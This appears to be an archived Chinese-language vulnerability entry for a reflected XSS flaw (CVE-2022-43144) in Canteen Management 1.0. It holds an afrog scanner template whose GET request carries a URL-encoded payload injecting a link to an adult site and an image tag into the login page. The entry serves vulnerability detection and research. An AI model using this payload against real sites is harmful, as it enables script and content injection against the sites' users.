---
title: 'canteen-management-2022-xss: Canteen Management 1.0 2022 XSS Reflected'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Canteen Management
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/canteen-management-2022-xss.yaml
biupoc_url: https://poc.biu.life/ti/Ne51p6Fue7kpaAz_drUm7_8HIc2u3BcggSGPJyGDKpl_OkgNXvV75nargUHzEuotbfw_lDBBpSfF296C2C2B5xooaOgSJrak1UjyHrVW5j8t
references:
- https://www.exploit-db.com/shellcodes/51062
- https://magikh0e.pl/exploits/2022/October/canteenmgmt102022-xss.txt
- https://www.nu11secur1ty.com/2022/10/
- https://nvd.nist.gov/vuln/detail/CVE-2022-43144
- https://github.com/mudassiruddin/CVE-2022-43144-Stored-XSS
- https://www.cvedetails.com/cve/CVE-2022-43144/
- https://inthewild.io/vuln/CVE-2022-43144
- https://www.sourcecodester.com/php/15688/canteen-management-system-project-source-code-php.html
---

# canteen-management-2022-xss: Canteen Management 1.0 2022 XSS Reflected

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ne51p6Fue7kpaAz_drUm7_8HIc2u3BcggSGPJyGDKpl_OkgNXvV75nargUHzEuotbfw_lDBBpSfF296C2C2B5xooaOgSJrak1UjyHrVW5j8t) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Canteen Management
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Canteen-Management-1.0-2022 存在 XSS-Reflected 漏洞。任意提供的 URL 参数的名称被复制到封装在双引号中的 HTML 标记属性的值中。攻击者可以制作一个非常恶意的 HTTPS URL 重定向到一个非常恶意的 URL。

## PoC

```yaml
id: canteen-management-2022-xss

info:
  name: Canteen Management 1.0 2022  XSS Reflected
  author: nu11secur1ty
  severity: medium
  verified: false
  description: |-
    Canteen-Management-1.0-2022 存在 XSS-Reflected 漏洞。任意提供的 URL 参数的名称被复制到封装在双引号中的 HTML 标记属性的值中。攻击者可以制作一个非常恶意的 HTTPS URL 重定向到一个非常恶意的 URL。
  reference:
    - https://github.com/nu11secur1ty/CVE-nu11secur1ty/tree/main/vendors/mayuri_k/2022/Canteen-Management
  tags: canteen-management,xss
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /login.php/lu555%22%3E%3Ca%20href=%22https://pornhub.com/%22%20target=%22_blank%22%20rel=%22noopener%20nofollow%20ugc%22%3E%20%3Cimg%20src=%22https://raw.githubusercontent.com/nu11secur1ty/XSSight/master/nu11secur1ty/images/IMG_0068.gif?token=GHSAT0AAAAAABXWGSKOH7MBFLEKF4M6Y3YCYYKADTQ&rs=1%22%20style=%22border:1px%20solid%20black;max-width:100%;%22%20alt=%22Photo%20of%20Byron%20Bay,%20one%20of%20Australia%27s%20best%20beaches!%22%3E%20%3C/a%3Emv2me
    expression: response.status == 200 && response.body.bcontains(b'action="/youthappam/login.php/lu555"') && response.body.bcontains(b'href="https:/pornhub.com/"')
expression: r0()
```

独立文件：[`pocs/2025/2025_canteen-management-2022-xss-canteen-management-1-0-2022-xss-reflected.yaml`](../../pocs/2025/2025_canteen-management-2022-xss-canteen-management-1-0-2022-xss-reflected.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/canteen-management-2022-xss.yaml
- https://www.exploit-db.com/shellcodes/51062
- https://magikh0e.pl/exploits/2022/October/canteenmgmt102022-xss.txt
- https://www.nu11secur1ty.com/2022/10/
- https://nvd.nist.gov/vuln/detail/CVE-2022-43144
- https://github.com/mudassiruddin/CVE-2022-43144-Stored-XSS
- https://www.cvedetails.com/cve/CVE-2022-43144/
- https://inthewild.io/vuln/CVE-2022-43144
- https://www.sourcecodester.com/php/15688/canteen-management-system-project-source-code-php.html
